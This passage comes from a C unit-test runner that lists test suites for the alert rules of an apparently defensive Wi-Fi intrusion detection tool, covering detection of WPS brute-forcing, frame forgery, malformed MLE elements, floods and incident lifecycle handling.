    RUN_TEST(test_wps_pin_brute_rotating_needs_one_shared_uuid);
    RUN_TEST(test_wps_pin_brute_cycles_are_per_bssid);
    RUN_TEST(test_wps_pin_brute_threshold_is_configurable);
    RUN_TEST(test_wps_thresholds_reject_nonpositive_values);

    TEST_SUITE("alerts: WPS lockout cycling (#82 wave 8)");
    RUN_TEST(test_wps_lockout_cycling_fires_at_threshold);
    RUN_TEST(test_wps_lockout_cycling_quiet_below_threshold);
    RUN_TEST(test_wps_lockout_cycling_window_is_an_hour);
    RUN_TEST(test_wps_lockout_cycling_quiet_when_locked_and_left);
    RUN_TEST(test_wps_lockout_cycling_counts_completions_not_transitions);
    RUN_TEST(test_wps_lockout_cycling_crit_on_my_bssid);
    RUN_TEST(test_wps_lockout_cycling_shares_the_views_counter);
    RUN_TEST(test_wps_lockout_threshold_is_configurable);

    TEST_SUITE("alerts: WPS PBC race (#82 wave 8)");
    RUN_TEST(test_wps_pbc_race_fires_above_threshold);
    RUN_TEST(test_wps_pbc_race_quiet_at_threshold);
    RUN_TEST(test_wps_pbc_race_needs_an_open_walk_window);
    RUN_TEST(test_wps_pbc_race_ignores_sessions_past_the_walk_time);
    RUN_TEST(test_wps_pbc_race_ignores_completed_registrations);
    RUN_TEST(test_wps_pbc_race_counts_per_bssid);
    RUN_TEST(test_wps_pbc_threshold_is_configurable);
    RUN_TEST(test_wps_rules_quiet_on_an_ordinary_bss);

    TEST_SUITE("alerts: PM-bit forgery (#107 shape A)");
    RUN_TEST(test_pm_forge_fires_warn_without_ownership);
    RUN_TEST(test_pm_forge_escalates_to_crit_on_my_bssid);
    RUN_TEST(test_pm_forge_quiet_with_no_contradiction);
    RUN_TEST(test_pm_forge_self_device_demoted_and_tagged);
    RUN_TEST(test_pm_forge_self_device_on_my_bssid_is_warn_not_crit);
    RUN_TEST(test_pm_forge_rostered_device_is_not_self);

    TEST_SUITE("alerts: queued-frame release (#107 shape B)");
    RUN_TEST(test_queue_evict_ages_out_of_the_report_window);
    RUN_TEST(test_queue_evict_warns_when_shape_a_corroborates);
    RUN_TEST(test_queue_evict_is_low_and_non_accusatory_uncorroborated);
    RUN_TEST(test_queue_evict_ownership_alone_does_not_escalate);
    RUN_TEST(test_queue_evict_crit_on_my_bssid_with_corroboration);
    RUN_TEST(test_queue_evict_stale_corroboration_does_not_escalate);
    RUN_TEST(test_queue_evict_quiet_below_the_threshold);

    TEST_SUITE("alerts: MLE invalid link_id (#104)");
    RUN_TEST(test_mle_invalid_link_id_fires);
    RUN_TEST(test_mle_invalid_link_id_quiet_when_clean);
    RUN_TEST(test_mle_invalid_link_id_fires_once_per_mld);
    RUN_TEST(test_mle_common_info_len_bad_fires);
    RUN_TEST(test_mle_common_info_len_bad_quiet_when_clean);
    RUN_TEST(test_mle_common_info_len_bad_fires_once_per_mld);
    RUN_TEST(test_mle_subelem_overrun_fires);
    RUN_TEST(test_mle_subelem_overrun_quiet_when_clean);
    RUN_TEST(test_mle_subelem_overrun_fires_once_per_mld);
    RUN_TEST(test_mld_mac_collision_fires);
    RUN_TEST(test_mld_mac_collision_quiet_when_clean);
    RUN_TEST(test_mld_mac_collision_fires_once_per_mld);
    RUN_TEST(test_mle_cross_link_cipher_downgrade_fires);
    RUN_TEST(test_mle_cross_link_cipher_downgrade_quiet_when_clean);
    RUN_TEST(test_mle_cross_link_cipher_downgrade_fires_once_per_mld);

    TEST_SUITE("alerts: engine eviction fairness (#96)");
    RUN_TEST(test_engine_fairness_a_flood_does_not_starve_another_rule);
    RUN_TEST(test_engine_fairness_one_rule_may_still_use_every_slot);
    RUN_TEST(test_engine_fairness_the_flood_yields_slots_as_others_fire);

    TEST_SUITE("alerts: incident lifecycle (#98)");
    RUN_TEST(test_lifecycle_create_emits_a_create_event);
    RUN_TEST(test_lifecycle_escalation_emits_an_escalate_event);
    RUN_TEST(test_lifecycle_unchanged_condition_100_ticks_is_silent);
    RUN_TEST(test_lifecycle_resolve_fires_once_and_only_once);
    RUN_TEST(test_lifecycle_recurrence_after_resolve_is_a_new_incident);
    RUN_TEST(test_lifecycle_reopen_count_on_the_second_create);

    TEST_SUITE("alerts: typed dedup keys (#112)");
    RUN_TEST(test_dga_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_cleartext_cred_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_captive_portal_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_sae_psk_split_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_ssid_confusion_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_twin_chain_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_rogue_dhcp_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_wps_pin_brute_key_distinguishes_long_prefix_pair);
    RUN_TEST(test_lifecycle_event_ids_are_unique_and_ordered);
    RUN_TEST(test_lifecycle_update_is_throttled_not_per_poll);
    RUN_TEST(test_lifecycle_surv_two_names_do_not_churn_updates);
    RUN_TEST(test_lifecycle_distinct_keys_are_distinct_incidents);
    RUN_TEST(test_lifecycle_two_twin_pairs_one_ssid_are_two_incidents);

    TEST_SUITE("alerts: spectrum-management absence on 5 GHz (#101 slice 3)");
    RUN_TEST(test_tpc_absent_fires_on_designated_5ghz);
    RUN_TEST(test_tpc_absent_quiet_when_tpc_report_present);
    RUN_TEST(test_tpc_absent_quiet_when_power_constraint_present);
    RUN_TEST(test_tpc_absent_quiet_on_24ghz);
    RUN_TEST(test_tpc_absent_quiet_on_6ghz);
    RUN_TEST(test_tpc_absent_quiet_on_legacy_phy);
    RUN_TEST(test_tpc_absent_quiet_on_someone_elses_ap);
    RUN_TEST(test_tpc_absent_matches_a_designated_ssid_too);
    RUN_TEST(test_tpc_absent_quiet_without_any_designation);
    RUN_TEST(test_tpc_absent_needs_the_observation_floor);
    RUN_TEST(test_tpc_absent_needs_more_than_one_beacon);
    RUN_TEST(test_tpc_absent_does_not_claim_an_ssid_match_is_yours);
    RUN_TEST(test_tpc_absent_quiet_with_no_first_seen);
    RUN_TEST(test_tpc_absent_is_one_alert_per_bssid);
    RUN_TEST(test_tpc_absent_detail_names_the_country_when_known);
    RUN_TEST(test_beacon_flood_threshold_is_tunable);
    RUN_TEST(test_beacon_flood_window_is_tunable);
    RUN_TEST(test_auth_flood_threshold_is_tunable);
    RUN_TEST(test_auth_flood_window_is_tunable);
    RUN_TEST(test_assoc_flood_threshold_is_tunable);
    RUN_TEST(test_assoc_flood_window_is_tunable);
    RUN_TEST(test_btm_abuse_threshold_is_tunable);
    RUN_TEST(test_btm_abuse_window_is_tunable);
    RUN_TEST(test_sa_query_flood_threshold_is_tunable);
    RUN_TEST(test_sa_query_flood_window_is_tunable);
    RUN_TEST(test_rts_flood_rate_is_tunable);
    RUN_TEST(test_rts_flood_sustain_is_tunable);
    RUN_TEST(test_probe_flood_frames_is_tunable);
    RUN_TEST(test_probe_flood_window_is_tunable);
    RUN_TEST(test_recurring_transit_threshold_is_tunable);
    RUN_TEST(test_recurring_transit_window_is_tunable);
    RUN_TEST(test_queue_evict_report_window_is_tunable);

    /* The inventory file the threat-intel tests share. */
    if (inv_tmp_made) { unlink(inv_tmp); inv_tmp_made = 0; inv_tmp[0] = '\0'; }
}
